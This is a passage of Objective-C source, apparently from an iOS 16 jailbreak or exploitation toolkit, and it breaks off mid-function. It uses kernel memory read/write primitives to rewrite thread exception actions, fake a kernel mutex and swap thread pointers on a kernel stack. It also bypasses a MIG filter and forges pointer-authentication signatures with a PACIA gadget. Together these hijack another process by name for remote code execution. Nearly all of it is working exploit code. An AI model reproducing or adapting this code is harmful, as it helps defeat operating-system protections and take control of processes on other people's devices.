     exc->exception,
     exc->codeFirst,
     exc->codeSecond,
     thread,
     firstPortAddr];
    [result appendFormat:@"%s: pc=0x%llx raw_pc=0x%llx lr=0x%llx raw_lr=0x%llx sp=0x%llx fp=0x%llx cpsr=0x%x flags=0x%x\n",
     stage,
     state->__pc,
     nativestrip(state->__pc),
     state->__lr,
     nativestrip(state->__lr),
     state->__sp,
     state->__fp,
     state->__cpsr,
     state->__flags];
    [result appendFormat:@"%s: x0=0x%llx x1=0x%llx x2=0x%llx x3=0x%llx x4=0x%llx x5=0x%llx x6=0x%llx x7=0x%llx\n",
     stage,
     state->__x[0],
     state->__x[1],
     state->__x[2],
     state->__x[3],
     state->__x[4],
     state->__x[5],
     state->__x[6],
     state->__x[7]];
    [result appendFormat:@"%s: x8=0x%llx x9=0x%llx x10=0x%llx x11=0x%llx x12=0x%llx x13=0x%llx x14=0x%llx x15=0x%llx\n",
     stage,
     state->__x[8],
     state->__x[9],
     state->__x[10],
     state->__x[11],
     state->__x[12],
     state->__x[13],
     state->__x[14],
     state->__x[15]];
    [result appendFormat:@"%s: x16=0x%llx x17=0x%llx x18=0x%llx x19=0x%llx x20=0x%llx x21=0x%llx x22=0x%llx x23=0x%llx\n",
     stage,
     state->__x[16],
     state->__x[17],
     state->__x[18],
     state->__x[19],
     state->__x[20],
     state->__x[21],
     state->__x[22],
     state->__x[23]];
    [result appendFormat:@"%s: x24=0x%llx x25=0x%llx x26=0x%llx x27=0x%llx x28=0x%llx\n",
     stage,
     state->__x[24],
     state->__x[25],
     state->__x[26],
     state->__x[27],
     state->__x[28]];

    if (thread) {
        uint64_t tro = thread_get_t_tro(thread);
        uint64_t actions = tro ? ds_kread64(tro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
        uint64_t guardAction = actions ? actions + (RC_EXC_GUARD_INDEX * RC_EXCEPTION_ACTION_SIZE) : 0;
        [result appendFormat:@"%s: thread_options32=0x%x ast=0x%x guard=0x%llx subcode=0x%llx kstack=0x%llx rop=0x%llx jop=0x%llx tro=0x%llx actions=0x%llx guard_action=0x%llx\n",
         stage,
         ds_kread32(thread + off_thread_options),
         ds_kread32(thread + off_thread_ast),
         ds_kread64(thread + off_thread_guard_exc_info_code),
         ds_kread64(thread + off_thread_guard_exc_info_code + 8),
         thread_get_kstackptr(thread),
         thread_get_rop_pid(thread),
         thread_get_jop_pid(thread),
         tro,
         actions,
         guardAction];
        if (guardAction) {
            [result appendFormat:@"%s: guard_action port=0x%llx behavior=0x%x flavor=0x%x expected_port=0x%llx\n",
             stage,
             ds_kread64(guardAction + RC_EXCEPTION_ACTION_PORT),
             ds_kread32(guardAction + RC_EXCEPTION_ACTION_BEHAVIOR),
             ds_kread32(guardAction + RC_EXCEPTION_ACTION_FLAVOR),
             firstPortAddr];
        }
    }
}

static const char *rc_ios16_pacia_mode_name(int mode) {
    switch (mode) {
        case 0: return "original-flags-raw-pc-lr";
        case 1: return "clear-all-signed-flags";
        case 2: return "clear-pc-flag-only";
        case 3: return "clear-lr-flags-only";
        case 4: return "original-flags-local-pacia-pc-lr";
        case 5: return "clear-all-local-pacia-pc-lr";
        default: return "unknown";
    }
}

- (BOOL)runFirstLandingPaciaProbeWithResult:(NSMutableString *)result
                              exceptionPort:(mach_port_t)exceptionPort
                                  exception:(excmsg *)exc
                                     thread:(uint64_t)thread
                              firstPortAddr:(uint64_t)firstPortAddr {
    if (!result || !exc) {
        return NO;
    }

    uint64_t gadget = findpacia();
    uint64_t address = nativestrip((uint64_t)getpid);
    uint64_t modifier = ptrauthstrdisc("pc");
    uint32_t originalFlags = exc->threadState.__flags;
    uint32_t clearAllFlags = originalFlags & ~(__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC |
                                               __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR |
                                               __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR);
    uint32_t mode = (uint32_t)g_rc_ios16_first_landing_pacia_mode;
    uint64_t diver = (uint64_t)originalFlags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
    uint64_t discPC = ptrauthblend(diver, ptrauthstrdisc("pc"));
    uint64_t discLR = ptrauthblend(diver, ptrauthstrdisc("lr"));
    arm_thread_state64_internal originalState = exc->threadState;
    arm_thread_state64_internal callState = exc->threadState;
    callState.__x[16] = address;
    callState.__x[17] = modifier;
    callState.__pc = nativestrip(gadget);
    callState.__lr = FAKE_LR_TROJAN_CREATOR;
    switch (mode) {
        case 0:
            callState.__flags = originalFlags;
            break;
        case 1:
            callState.__flags = clearAllFlags;
            break;
        case 2:
            callState.__flags = originalFlags & ~__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC;
            break;
        case 3:
            callState.__flags = originalFlags & ~(__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR |
                                                  __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR);
            break;
        case 4:
            callState.__pc = pacia(nativestrip(gadget), discPC);
            callState.__lr = pacia(FAKE_LR_TROJAN_CREATOR, discLR);
            callState.__flags = originalFlags;
            break;
        case 5:
            callState.__pc = pacia(nativestrip(gadget), discPC);
            callState.__lr = pacia(FAKE_LR_TROJAN_CREATOR, discLR);
            callState.__flags = clearAllFlags;
            break;
        default:
            callState.__flags = clearAllFlags;
            break;
    }

    [result appendFormat:@"probe: mode=%u(%s) gadget=0x%llx address=0x%llx modifier=0x%llx diver=0x%llx disc_pc=0x%llx disc_lr=0x%llx original_flags=0x%x call_pc=0x%llx raw_call_pc=0x%llx call_lr=0x%llx raw_call_lr=0x%llx call_flags=0x%x\n",
     mode,
     rc_ios16_pacia_mode_name((int)mode),
     gadget,
     address,
     modifier,
     diver,
     discPC,
     discLR,
     originalFlags,
     callState.__pc,
     nativestrip(callState.__pc),
     callState.__lr,
     nativestrip(callState.__lr),
     callState.__flags];
    if (!gadget) {
        [result appendString:@"probe: findpacia failed\n"];
        if (thread) {
            rc_ios16_clear_guard_ast_from_cpu(thread, "first-landing-pacia-no-gadget");
            clearguardexc(thread);
        }
        BOOL repliedOriginal = statereply(exc, &originalState);
        [result appendFormat:@"probe: reply_original_state=%d\n", repliedOriginal];
        return NO;
    }

    if (thread) {
        rc_ios16_clear_guard_ast_from_cpu(thread, "first-landing-pacia-before-reply");
        clearguardexc(thread);
    }

    BOOL replied = statereply(exc, &callState);
    [result appendFormat:@"probe: reply_to_gadget=%d\n", replied];
    if (!replied) {
        return NO;
    }

    excmsg exc2;
    memset(&exc2, 0, sizeof(exc2));
    BOOL gotSecond = waitexc(exceptionPort, &exc2, 1500, false);
    [result appendFormat:@"probe: got_second_exception=%d\n", gotSecond];
    if (!gotSecond) {
        return NO;
    }

    rc_append_exception_state_inventory(result, "pacia-return", &exc2, thread, firstPortAddr);
    uint64_t signedAddress = exc2.threadState.__x[16];
    [result appendFormat:@"probe: signed=0x%llx changed=%d stripped=0x%llx\n",
     signedAddress,
     signedAddress != address,
     nativestrip(signedAddress)];

    if (thread) {
        rc_ios16_clear_guard_ast_from_cpu(thread, "first-landing-pacia-before-restore");
        clearguardexc(thread);
    }
    BOOL restored = statereply(&exc2, &originalState);
    [result appendFormat:@"probe: restore_original_state=%d\n", restored];
    return restored;
}

- (BOOL)preflightRemotePaciaGadgetForProcessIOS16:(const char *)process result:(NSMutableString *)result {
    const uint32_t expectedGadget[] = {
        0xDAC10230,
        0xAA1003E0,
        0xD65F03C0,
    };
    uint32_t remoteGadget[sizeof(expectedGadget) / sizeof(expectedGadget[0])] = {0};
    uint64_t gadget = findpacia();
    uint64_t proc = process ? proc_find_by_name(process) : 0;
    uint64_t task = proc ? proc_task(proc) : 0;
    uint64_t vmMap = task ? task_get_vm_map(task) : 0;
    BOOL readOK = NO;
    BOOL match = NO;
    uint64_t gadgetPage = nativestrip(gadget) & ~PAGE_MASK;
    __block uint64_t containingStart = 0;
    __block uint64_t containingEnd = 0;
    __block uint64_t containingEntry = 0;

    _taskAddr = task;
    _vmMap = vmMap;
    if (gadget && _vmMap) {
        @try {
            vmmapiterateentries(_vmMap, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
                if (nativestrip(gadget) >= start && nativestrip(gadget) < end) {
                    containingStart = start;
                    containingEnd = end;
                    containingEntry = entry;
                    *stop = YES;
                }
            });
        } @catch (NSException *exception) {
            [result appendFormat:@"preflight: vmmap_iter_exception name=%@ reason=%@\n",
             exception.name,
             exception.reason];
        }
        if (containingEntry) {
            uint64_t objectOrDelta = 0;
            uint64_t aliasRaw = 0;
            uint32_t entryStartWord = 0;
            BOOL entryStartMapOK = NO;
            uint32_t gadgetPageWord = 0;
            BOOL gadgetPageMapOK = NO;
            @try {
                objectOrDelta = ds_kread64(containingEntry + off_vm_map_entry_vme_object_or_delta);
                aliasRaw = ds_kread64(containingEntry + off_vm_map_entry_vme_alias);
            } @catch (NSException *exception) {
                [result appendFormat:@"preflight: entry_read_exception name=%@ reason=%@\n",
                 exception.name,
                 exception.reason];
            }
            @try {
                struct vmshmem shmem = vmmapremotepage(_vmMap, containingStart);
                entryStartMapOK = shmem.used;
                if (shmem.used) {
                    entryStartWord = *(volatile uint32_t *)(uintptr_t)shmem.localAddress;
                    mach_vm_deallocate(mach_task_self_, shmem.localAddress, PAGE_SIZE);
                }
            } @catch (NSException *exception) {
                [result appendFormat:@"preflight: entry_start_map_exception name=%@ reason=%@\n",
                 exception.name,
                 exception.reason];
            }
            @try {
                struct vmshmem shmem = vmmapremotepage(_vmMap, gadgetPage);
                gadgetPageMapOK = shmem.used;
                if (shmem.used) {
                    gadgetPageWord = *(volatile uint32_t *)((uintptr_t)shmem.localAddress + (nativestrip(gadget) & PAGE_MASK));
                    memcpy(remoteGadget, (void *)((uintptr_t)shmem.localAddress + (nativestrip(gadget) & PAGE_MASK)), sizeof(remoteGadget));
                    mach_vm_deallocate(mach_task_self_, shmem.localAddress, PAGE_SIZE);
                    readOK = YES;
                    match = memcmp(remoteGadget, expectedGadget, sizeof(expectedGadget)) == 0;
                }
            } @catch (NSException *exception) {
                [result appendFormat:@"preflight: gadget_page_map_exception name=%@ reason=%@\n",
                 exception.name,
                 exception.reason];
            }
            [result appendFormat:@"preflight: containing_entry start=0x%llx end=0x%llx entry=0x%llx object_or_delta=0x%llx alias_raw=0x%llx gadget_page=0x%llx page_delta=0x%llx\n",
             containingStart,
             containingEnd,
             containingEntry,
             (unsigned long long)objectOrDelta,
             aliasRaw,
             gadgetPage,
             gadgetPage >= containingStart ? gadgetPage - containingStart : 0];
            [result appendFormat:@"preflight: entry_start_map_ok=%d entry_start_word=0x%08x gadget_page_map_ok=%d gadget_page_word=0x%08x\n",
             entryStartMapOK,
             entryStartWord,
             gadgetPageMapOK,
             gadgetPageWord];
        } else {
            [result appendFormat:@"preflight: containing_entry not_found gadget_page=0x%llx\n", gadgetPage];
        }
    }
    if (gadget && _vmMap && !readOK) {
        @try {
            readOK = [self remoteRead:nativestrip(gadget) to:remoteGadget size:sizeof(remoteGadget)];
        } @catch (NSException *exception) {
            [result appendFormat:@"preflight: remote_read_exception name=%@ reason=%@\n",
             exception.name,
             exception.reason];
            readOK = NO;
        }
        match = readOK && memcmp(remoteGadget, expectedGadget, sizeof(expectedGadget)) == 0;
    }

    [result appendFormat:@"preflight: process=%s proc=0x%llx task=0x%llx vmmap=0x%llx local_gadget=0x%llx read_ok=%d match=%d bytes=%08x %08x %08x expected=%08x %08x %08x\n",
     process ? process : "(null)",
     proc,
     task,
     vmMap,
     gadget,
     readOK,
     match,
     remoteGadget[0],
     remoteGadget[1],
     remoteGadget[2],
     expectedGadget[0],
     expectedGadget[1],
     expectedGadget[2]];
    return match;
}

- (void)rememberIOS16ExceptionActionsForThreadRo:(uint64_t)threadRo originalActions:(uint64_t)actions {
    if (!threadRo) {
        return;
    }

    for (int i = 0; i < g_rc_ios16_exception_actions_restore_count; i++) {
        if (g_rc_ios16_exception_actions_restore[i].threadRo == threadRo) {
            return;
        }
    }

    if (g_rc_ios16_exception_actions_restore_count >= (int)(sizeof(g_rc_ios16_exception_actions_restore) / sizeof(g_rc_ios16_exception_actions_restore[0]))) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) exception-actions restore table full, not tracking tro=0x%llx\n", threadRo);
        fflush(stdout);
        return;
    }

    g_rc_ios16_exception_actions_restore[g_rc_ios16_exception_actions_restore_count].threadRo = threadRo;
    g_rc_ios16_exception_actions_restore[g_rc_ios16_exception_actions_restore_count].actions = actions;
    g_rc_ios16_exception_actions_restore_count++;
}

- (void)restoreIOS16ExceptionActions {
    [self restoreIOS16ExceptionActionsSkippingThreadRo:0];
}

- (void)restoreIOS16ExceptionActionsSkippingThreadRo:(uint64_t)skipThreadRo {
    RC_IOS16_DEBUG_LOG("(rc.iOS16) restore exc-actions begin count=%d\n", g_rc_ios16_exception_actions_restore_count);
    fflush(stdout);

    for (int i = 0; i < g_rc_ios16_exception_actions_restore_count; i++) {
        uint64_t tro = g_rc_ios16_exception_actions_restore[i].threadRo;
        uint64_t actions = g_rc_ios16_exception_actions_restore[i].actions;
        if (skipThreadRo && tro == skipThreadRo) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) restore exc-actions skip current tro=0x%llx original=0x%llx\n", tro, actions);
            fflush(stdout);
            continue;
        }
        BOOL restored = rc_ios16_write64_in_zone_block(tro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS, actions);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) restore exc-actions tro=0x%llx original=0x%llx restored=%d\n", tro, actions, restored);
        fflush(stdout);
    }
    g_rc_ios16_exception_actions_restore_count = 0;
}

- (BOOL)verifyIOS16ExceptionActionsForThread:(uint64_t)thread exceptionPort:(mach_port_t)exceptionPort stage:(const char *)stage {
    uint64_t tro = thread_get_t_tro(thread);
    uint64_t actions = tro ? ds_kread64(tro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t guardAction = actions + (RC_EXC_GUARD_INDEX * RC_EXCEPTION_ACTION_SIZE);
    uint64_t expectedPort = rc_task_get_ipc_port_object(task_self(), exceptionPort);
    uint64_t port = actions ? ds_kread64(guardAction + RC_EXCEPTION_ACTION_PORT) : 0;
    uint32_t behavior = actions ? ds_kread32(guardAction + RC_EXCEPTION_ACTION_BEHAVIOR) : 0;
    uint32_t flavor = actions ? ds_kread32(guardAction + RC_EXCEPTION_ACTION_FLAVOR) : 0;
    uint32_t expectedBehavior = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    uint32_t expectedFlavor = ARM_THREAD_STATE64;
    BOOL ok = actions &&
              rc_kernel_ptr_matches(port, expectedPort) &&
              behavior == expectedBehavior &&
              flavor == expectedFlavor;

    RC_IOS16_DEBUG_LOG("(rc.iOS16) verify exc-actions %s: thread=0x%llx tro=0x%llx actions=0x%llx guard_action=0x%llx port=0x%llx expected_port=0x%llx behavior=0x%x expected_behavior=0x%x flavor=0x%x expected_flavor=0x%x ok=%d\n",
           stage ? stage : "unknown", thread, tro, actions, guardAction, port, expectedPort, behavior, expectedBehavior, flavor, expectedFlavor, ok);
    fflush(stdout);
    return ok;
}

- (BOOL)installIOS16SharedDummyExceptionActionsForThread:(uint64_t)thread exceptionPort:(mach_port_t)exceptionPort exceptionMask:(uint32_t)exceptionMask {
    kern_return_t kr = thread_set_exception_ports(_dummyThreadMach,
                                                  exceptionMask,
                                                  exceptionPort,
                                                  EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                                  ARM_THREAD_STATE64);
    uint64_t targetTro = thread_get_t_tro(thread);
    uint64_t dummyTro = _dummyThreadTro;
    uint64_t targetOldActions = targetTro ? ds_kread64(targetTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t dummyActions = dummyTro ? ds_kread64(dummyTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    RC_IOS16_DEBUG_LOG("(rc.iOS16) shared-actions fallback: kr=0x%x thread=0x%llx target_tro=0x%llx target_old_actions=0x%llx dummy_tro=0x%llx dummy_actions=0x%llx mask=0x%x\n",
           kr, thread, targetTro, targetOldActions, dummyTro, dummyActions, exceptionMask);
    fflush(stdout);

    if (!rc_is_kernel_ptr(targetTro)) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) shared-actions fallback rejected invalid target tro: thread=0x%llx tro=0x%llx\n", thread, targetTro);
        fflush(stdout);
        return NO;
    }
    if (!rc_is_kernel_ptr(dummyActions)) {
        return NO;
    }

    [self rememberIOS16ExceptionActionsForThreadRo:targetTro originalActions:targetOldActions];
    uint64_t writeAddr = targetTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS;
    BOOL wrote = rc_ios16_write64_in_zone_block(writeAddr, dummyActions);
    uint64_t after = ds_kread64(writeAddr);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) shared-actions fallback write: addr=0x%llx value=0x%llx wrote=%d after=0x%llx\n",
           writeAddr, dummyActions, wrote, after);
    fflush(stdout);

    return wrote && rc_kernel_ptr_matches(after, dummyActions);
}

- (BOOL)setExceptionPortOnThreadIOS16:(mach_port_t)exceptionPort forThread:(uint64_t)currThread useMigFilterBypass:(BOOL)useMigFilterBypass {
    self.lastError = nil;
    bool success = false;
    void *thread_set_exception_ports_addr = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void *pthread_exit_addr = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!thread_set_exception_ports_addr || !pthread_exit_addr) {
        return false;
    }

    pthread_t pthread = NULL;
    int pthreadErr = pthread_create_suspended_np(&pthread, NULL,
        (void *(*)(void *))thread_set_exception_ports_addr, NULL);
    if (pthreadErr != 0 || !pthread) {
        return false;
    }

    mach_port_t machThread = pthread_mach_thread_np(pthread);
    if (machThread == MACH_PORT_NULL) {
        pthread_cancel(pthread);
        return false;
    }

    uint64_t machThreadAddr = rc_task_get_ipc_port_kobject(task_self(), machThread);
    if (!machThreadAddr) {
        pthread_cancel(pthread);
        return false;
    }

    if (useMigFilterBypass) {
        mig_bypass_monitor_threads(_selfThreadAddr, machThreadAddr);
    }

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        pthread_cancel(pthread);
        return false;
    }

    arm_thread_state64_set_pc_fptr(state, thread_set_exception_ports_addr);
    arm_thread_state64_set_lr_fptr(state, pthread_exit_addr);

    uint64_t exceptionMask = EXC_MASK_GUARD |
                             EXC_MASK_BAD_ACCESS |
                             EXC_MASK_BAD_INSTRUCTION |
                             EXC_MASK_BREAKPOINT |
                             EXC_MASK_ARITHMETIC;

    state.__x[0] = _dummyThreadMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.__x[4] = ARM_THREAD_STATE64;

    if (useMigFilterBypass) {
        usleep(100000);
    }

    if (!threadsetstate(machThread, machThreadAddr, &state)) {
        pthread_cancel(pthread);
        return false;
    }

    if (useMigFilterBypass) {
        usleep(100000);
    }

    rc_ios16_log_exception_probe("before-mutex", machThreadAddr, _dummyThreadAddr, _selfThreadAddr, _selfThreadCtid);

    uint32_t dummyOriginalMutex = ds_kread32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data);
    ds_kwrite32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data, RC_IOS16_LCK_MTX_INTERLOCK_ONLY);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) dummy mutex fake state=0x%x strategy=interlock-only self_ctid=0x%x dummy_ctid=0x%x\n",
           ds_kread32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data),
           _selfThreadCtid,
           ds_kread32(_dummyThreadAddr + off_thread_ctid));
    fflush(stdout);

    rc_ios16_log_exception_probe("after-mutex", machThreadAddr, _dummyThreadAddr, _selfThreadAddr, _selfThreadCtid);

    if (!threadresume(machThread)) {
        self.lastError = [NSString stringWithFormat:@"iOS16 setExceptionPort helper thread_resume failed thread=0x%llx", currThread];
        pthread_cancel(pthread);
        return false;
    }
    RC_IOS16_DEBUG_LOG("(rc.iOS16) helper thread_resume OK mach=0x%x helper=0x%llx target=0x%llx\n",
           machThread,
           machThreadAddr,
           currThread);
    fflush(stdout);

    uint64_t targetTro = thread_get_t_tro(currThread);
    uint64_t targetActionsBefore = targetTro ? ds_kread64(targetTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    if (targetTro) {
        [self rememberIOS16ExceptionActionsForThreadRo:targetTro originalActions:targetActionsBefore];
    }

    for (int i = 0; i < 10; i++) {
        usleep(200000);

        uint64_t kstack = thread_get_kstackptr(machThreadAddr);
        if (!kstack) {
            printf("(rc) [iter %d] Failed to get kstack. Retry...\n", i);
            fflush(stdout);
            continue;
        }

        RC_IOS16_DEBUG_LOG("(rc.iOS16) after-resume initial kstack=0x%llx spin=%d\n", kstack, i);
        fflush(stdout);

        uint64_t kernelSP = ds_kread64(kstack + off_arm_kernel_saved_state_sp);
        if (!kernelSP) {
            printf("(rc) [iter %d] Failed to get SP. Retry...\n", i);
            fflush(stdout);
            continue;
        }

        uint64_t pageBase = trunc_page(kernelSP);
        uint64_t searchBase = pageBase;
        size_t searchSize = 0x4000;
        uint8_t *dataBuff = malloc(searchSize);
        if (!dataBuff) {
            break;
        }
        memset(dataBuff, 0, searchSize);
        ds_kreadbuf(searchBase, dataBuff, searchSize);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) [iter %d] dummy mutex after-kstack data=0x%x raw64=0x%llx\n",
               i,
               ds_kread32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data),
               ds_kread64(_dummyThreadAddr + off_thread_mutex_lck_mtx_data));
        fflush(stdout);

        size_t exceptionMaskOff = 0;
        uint64_t exceptionMaskValue = 0;
        BOOL hasExceptionMask = rc_find_kernel_ptr_match(dataBuff, searchSize, exceptionMask, &exceptionMaskOff, &exceptionMaskValue);
        size_t dummyMachOff = 0;
        uint64_t dummyMachValue = 0;
        BOOL hasDummyMach = rc_find_kernel_ptr_match(dataBuff, searchSize, _dummyThreadMach, &dummyMachOff, &dummyMachValue);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) [iter %d] stack probes: exceptionMask=0x%llx off=%s0x%zx dummyMach=0x%llx off=%s0x%zx\n",
               i,
               exceptionMask,
               hasExceptionMask ? "" : "NO+",
               exceptionMaskOff,
               (uint64_t)_dummyThreadMach,
               hasDummyMach ? "" : "NO+",
               dummyMachOff);
        fflush(stdout);

        size_t foundOffset = 0;
        uint64_t foundValue = 0;
        BOOL found = rc_find_kernel_ptr_match(dataBuff, searchSize, _dummyThreadTro, &foundOffset, &foundValue);
        free(dataBuff);
        if (!found) {
            printf("(rc) [iter %d] Couldn't find g_RC_dummyThreadTro=0x%llx in pageBase=0x%llx\n", i, _dummyThreadTro, pageBase);
            fflush(stdout);
            rc_ios16_log_plausible_tro_stack_slots(searchBase, searchSize, targetTro);
            continue;
        }

        RC_IOS16_DEBUG_LOG("(rc.iOS16) [iter %d] Found PAC-stripped TRO match value=0x%llx needle=0x%llx\n",
               i, foundValue, _dummyThreadTro);
        fflush(stdout);

        int replaceCount = rc_ios16_replace_kernel_ptr_matches(searchBase, searchSize, _dummyThreadTro, targetTro);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO replace-all count=%d searchBase=0x%llx size=0x%zx\n",
               replaceCount, searchBase, searchSize);
        fflush(stdout);
        if (replaceCount <= 0) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO replace-all failed, retrying\n");
            fflush(stdout);
            continue;
        }

        uint64_t savedX27Addr = kstack + RC_IOS16_KERNEL_SAVED_X27;
        uint64_t savedX27Before = ds_kread64(savedX27Addr);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) [iter %d] saved-x27 addr=0x%llx value=0x%llx dummyTro=0x%llx targetTro=0x%llx\n",
               i, savedX27Addr, savedX27Before, _dummyThreadTro, targetTro);
        BOOL savedX27Matched = rc_kernel_ptr_matches(savedX27Before, _dummyThreadTro);
        if (savedX27Matched) {
            ds_kwrite64_exact(savedX27Addr, targetTro);
        }
        uint64_t savedX27After = ds_kread64(savedX27Addr);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) saved-x27 TRO replace addr=0x%llx before=0x%llx matched=%d after=0x%llx\n",
               savedX27Addr, savedX27Before, savedX27Matched, savedX27After);
        fflush(stdout);
        if (savedX27Matched && rc_kernel_ptr_matches(savedX27After, targetTro)) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) saved-x27 TRO swap SUCCESS!\n");
        } else if (savedX27Matched) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) saved-x27 TRO swap verify failed after=0x%llx\n", savedX27After);
        } else {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) saved-x27 TRO swap observation only\n");
        }
        fflush(stdout);

        uint32_t restoredMutex = dummyOriginalMutex;
        ds_kwrite32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data, restoredMutex);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) early mutex restore after TRO swap: restored=0x%x current=0x%x\n",
               restoredMutex,
               ds_kread32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data));
        fflush(stdout);

        usleep(100000);
        if ([self verifyIOS16ExceptionActionsForThread:currThread exceptionPort:exceptionPort stage:"after-stack-swap"] ||
            [self verifyIOS16ExceptionActionsForThread:currThread exceptionPort:exceptionPort stage:"after-stack-swap-final"]) {
            success = true;
            break;
        }

        RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO swap did not install usable EXC_GUARD action, trying shared dummy actions\n");
        fflush(stdout);
        if ([self installIOS16SharedDummyExceptionActionsForThread:currThread exceptionPort:exceptionPort exceptionMask:(uint32_t)exceptionMask] &&
            [self verifyIOS16ExceptionActionsForThread:currThread exceptionPort:exceptionPort stage:"after-shared-actions"]) {
            success = true;
            break;
        }

        RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO swap did not install usable EXC_GUARD action\n");
        fflush(stdout);
    }

    int helperCleanupSpin = 0;
    uint64_t helperKstack = 0;
    for (; helperCleanupSpin < 5000; helperCleanupSpin++) {
        helperKstack = thread_get_kstackptr(machThreadAddr);
        if (!helperKstack) {
            break;
        }
        usleep(1000);
    }
    uint64_t helperWaitEvent = ds_kread64(machThreadAddr + off_thread_mutex_lck_mtx_data);
    uint64_t targetActions = targetTro ? ds_kread64(targetTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t dummyActions = _dummyThreadTro ? ds_kread64(_dummyThreadTro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    RC_IOS16_DEBUG_LOG("(rc.iOS16) helper cleanup after mutex restore: spin=%d helper_kstack=0x%llx observation_only=%d dummy_mutex=0x%x helper_wait_event=0x%llx target_thread=0x%llx target_tro=0x%llx target_actions=0x%llx dummy_tro=0x%llx dummy_actions=0x%llx\n",
           helperCleanupSpin,
           helperKstack,
           !success,
           ds_kread32(_dummyThreadAddr + off_thread_mutex_lck_mtx_data),
           helperWaitEvent,
           currThread,
           targetTro,
           targetActions,
           _dummyThreadTro,
           dummyActions);
    fflush(stdout);

    if (helperKstack) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) helper still in kernel after observation, leaving pthread untouched\n");
        fflush(stdout);
    }

    printf("(rc) set_exception_port_on_thread returning success=%d\n", success);
    fflush(stdout);
    if (!success) {
        self.lastError = [NSString stringWithFormat:@"iOS16 setExceptionPort failed before first exception thread=0x%llx helper=0x%llx", currThread, machThreadAddr];
    }

    thread_set_exception_ports(_dummyThreadMach, 0, exceptionPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);

    if (useMigFilterBypass) {
        usleep(100000);
    }

    return success;
}

- (int)initRemoteCallForProcessIOS16:(const char *)process useMigFilterBypass:(BOOL)useMigFilterBypass {
    self.lastError = nil;
    if (!process || process[0] == '\0') {
        self.lastError = @"iOS16 RemoteCall missing process name";
        return -1;
    }

    _liveContainerRuntime = islcruntime();
    uint64_t procAddr = proc_find_by_name(process);
    if (!procAddr) {
        printf("(rc) Unable to find process: %s\n", process);
        return -1;
    }
    _pid = (int)ds_kread32(procAddr + off_proc_p_pid);
    printf("(rc) process: %s, pid: %d\n",  process, _pid);
    _taskAddr = proc_task(procAddr);
    if (!_taskAddr) {
        return -1;
    }

    mach_port_t firstExceptionPort = createexcport();
    mach_port_t secondExceptionPort = createexcport();
    printf("(rc) firstExceptionPort: 0x%x, secondExceptionPort: 0x%x\n", firstExceptionPort, secondExceptionPort);
    if (!firstExceptionPort || !secondExceptionPort) {
        printf("(rc) Couldn't create exception ports\n");
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }

    if (!rc_excguard_acquire(_taskAddr, _pid, &_targetExcGuardOriginal)) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    _targetExcGuardSaved = true;

    mach_exception_code_t guardCode = 0;
    EXC_GUARD_ENCODE_TYPE(guardCode, GUARD_TYPE_MACH_PORT);
    EXC_GUARD_ENCODE_FLAVOR(guardCode, kGUARD_EXC_INVALID_RIGHT);
    EXC_GUARD_ENCODE_TARGET(guardCode, 0xf503ULL);

    uint64_t selfTask = task_self();
